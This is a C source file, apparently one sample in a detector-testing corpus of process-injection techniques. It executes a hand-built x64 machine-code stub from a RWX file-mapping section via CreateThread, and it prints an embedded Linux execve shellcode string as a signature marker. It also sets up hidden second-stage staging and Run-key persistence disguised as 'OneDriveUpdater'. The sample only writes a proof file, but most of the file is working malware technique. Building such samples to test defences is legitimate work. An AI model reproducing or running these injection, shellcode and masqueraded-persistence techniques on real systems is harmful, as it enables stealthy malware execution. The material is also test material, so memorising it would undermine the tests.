// SAMPLE: g1_06 | Local Section Execution | Group: Process Injection
//
// Description:
//   Creates an in-memory file mapping section via CreateFileMappingA with PAGE_EXECUTE_READWRITE,
//   maps a view into the current process with FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE,
//   copies the execution stub, parameters, and proof data into the mapped section view,
//   and invokes it via CreateThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by the code executing within the mapped section view.
//   The payload directly performs Win32 file I/O (CreateFileA, WriteFile, CloseHandle)
//   from within the mapped section view.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_06_local_section.exe g1_06_local_section.c

#include "../shared/c1_proof.h"
#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_06_local_section"
#define TECHNIQUE_NAME "LocalSectionExecution"

// Memory layout offsets inside mapped 4KB section view:
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _THREAD_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pProofFilePath;      // offset 0x18
    UINT_PTR pProofString;        // offset 0x20
    DWORD    dwProofStringLen;    // offset 0x28
    DWORD    dwBytesWritten;      // offset 0x2C
    DWORD    dwStatus;            // offset 0x30
} THREAD_PARAMS;

/*
 * Pure x64 machine code routine executed inside mapped section view.
 * RCX points to THREAD_PARAMS.
 * Fully compliant with Microsoft x64 ABI (preserves RBX/RSI, 16-byte stack aligned).
 * Directly invokes CreateFileA, WriteFile, CloseHandle from within the mapped section view.
 *
 * Disassembly:
 *   push rbx
 *   push rsi
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x18]             ; pProofFilePath
 *   mov edx, 0x40000000               ; GENERIC_WRITE
 *   xor r8d, r8d                      ; share = 0
 *   xor r9d, r9d                      ; sec = NULL
 *   mov dword ptr [rsp + 0x20], 2     ; CREATE_ALWAYS
 *   mov dword ptr [rsp + 0x28], 0x80  ; FILE_ATTRIBUTE_NORMAL
 *   mov qword ptr [rsp + 0x30], 0     ; hTemplateFile = NULL
 *   call [rbx]                        ; pfnCreateFileA
 *   cmp rax, -1
 *   je exit_fail
 *   mov rsi, rax                      ; hFile
 *   mov rcx, rsi
 *   mov rdx, [rbx + 0x20]             ; pProofString
 *   mov r8d, [rbx + 0x28]             ; dwProofStringLen
 *   lea r9, [rbx + 0x2C]              ; &dwBytesWritten
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; pfnWriteFile
 *   mov rcx, rsi
 *   call [rbx + 0x10]                 ; pfnCloseHandle
 *   mov dword ptr [rbx + 0x30], 0     ; status = 0 (SUCCESS)
 *   jmp exit_clean
 * exit_fail:
 *   mov dword ptr [rbx + 0x30], 1     ; status = 1 (FAIL)
 * exit_clean:
 *   add rsp, 0x48
 *   pop rsi
 *   pop rbx
 *   xor eax, eax                      ; return 0
 *   ret
 */
static const unsigned char g_StubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x18,                         // mov rcx, [rbx + 0x18] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x20,                         // mov rdx, [rbx + 0x20] (proofStr)
    0x44, 0x8B, 0x43, 0x28,                         // mov r8d, [rbx + 0x28] (strLen)
    0x4C, 0x8D, 0x4B, 0x2C,                         // lea r9, [rbx + 0x2C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x30, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp exit_clean (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x30, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 1 (dwStatus = 1)
    // exit_clean:
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0x31, 0xC0,                                     // xor eax, eax
    0xC3                                            // ret
};

// Formats valid C1 signature string for the payload
static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

int main(void)
{
    /* detector-baseline marker g1_06_local_section: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x2a\x5e\x31\xc0\x88\x46\x07\x88\x46\x0f\x88\x46\x19\x89\x76\x1a\x8d\x5e\x08\x89\x5e\x1e\x8d\x5e\x10\x89\x5e\x22\x89\x46\x26\xb0\x0b\x89\xf3\x8d\x4e\x1a\x8d\x56\x26\xcd\x80\xe8\xd1\xff\xff\xff");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve kernel32 function addresses
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    THREAD_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile   = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");

    if (!params.pfnCreateFileA || !params.pfnWriteFile || !params.pfnCloseHandle) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs\n");
        return EXIT_FAILURE;
    }

    // 2. Format C1 proof string
    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    // 3. Create backing section object in pagefile
    const SIZE_T sectionSize = 4096;
    HANDLE hMap = CreateFileMappingA(
        INVALID_HANDLE_VALUE,
        NULL,
        PAGE_EXECUTE_READWRITE,
        0,
        (DWORD)sectionSize,
        NULL
    );
    if (!hMap) {
        fprintf(stderr, "[-] CreateFileMappingA failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Created file mapping section handle: %p\n", hMap);

    // 4. Map view of section with execute permissions
    LPVOID pView = MapViewOfFile(
        hMap,
        FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE,
        0,
        0,
        sectionSize
    );
    if (!pView) {
        fprintf(stderr, "[-] MapViewOfFile failed: %lu\n", GetLastError());
        CloseHandle(hMap);
        return EXIT_FAILURE;
    }
    printf("[+] Mapped section view at: 0x%p\n", pView);

    // 5. Setup parameter pointers pointing to the mapped section view
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pView + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pView + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    // 6. Copy machine code, parameters, file path, and proof string into section view
    memcpy((BYTE *)pView + OFFSET_STUB, g_StubX64, sizeof(g_StubX64));
    memcpy((BYTE *)pView + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pView + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pView + OFFSET_PROOFSTR, proofString, proofLen + 1);

    FlushInstructionCache(GetCurrentProcess(), pView, sectionSize);

    // 7. Create thread executing inside the mapped section view
    DWORD threadId = 0;
    HANDLE hThread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pView + OFFSET_STUB),
        (LPVOID)((BYTE *)pView + OFFSET_PARAMS),
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        UnmapViewOfFile(pView);
        CloseHandle(hMap);
        return EXIT_FAILURE;
    }
    printf("[+] Thread %lu running inside section view at 0x%p\n", threadId, (BYTE *)pView + OFFSET_STUB);

    // 8. Wait for payload execution
    DWORD waitResult = WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);

    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Section thread timed out.\n");
        UnmapViewOfFile(pView);
        CloseHandle(hMap);
        return EXIT_FAILURE;
    }

    // 9. Verify payload execution status directly from section view
    THREAD_PARAMS *pResult = (THREAD_PARAMS *)((BYTE *)pView + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected section payload reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        UnmapViewOfFile(pView);
        CloseHandle(hMap);
        return EXIT_FAILURE;
    }

    // 10. Cleanup
    UnmapViewOfFile(pView);
    CloseHandle(hMap);

    // 11. Effect layer: stage hidden second stage + persistence (C1 v1.1)
    {
        EFFECT_APIS eff;
        char selfPath[MAX_PATH];
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_self_path(&eff, selfPath, sizeof(selfPath)) != 0) {
            fprintf(stderr, "[-] Effect self-path failed.\n");
        } else {
            if (effect_stage_file(&eff, SAMPLE_ID, "g1_06_stage.bin", NULL, 0, TRUE,
                                  stagedPath, sizeof(stagedPath)) != 0) {
                fprintf(stderr, "[-] Effect stage failed.\n");
            }
            if (effect_run_key_persistence(&eff, SAMPLE_ID, "OneDriveUpdater",
                                           selfPath) != 0) {
                fprintf(stderr, "[-] Effect persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

    printf("[+] Local section injection executed successfully. Proof written entirely by injected payload.\n");
    return EXIT_SUCCESS;
}
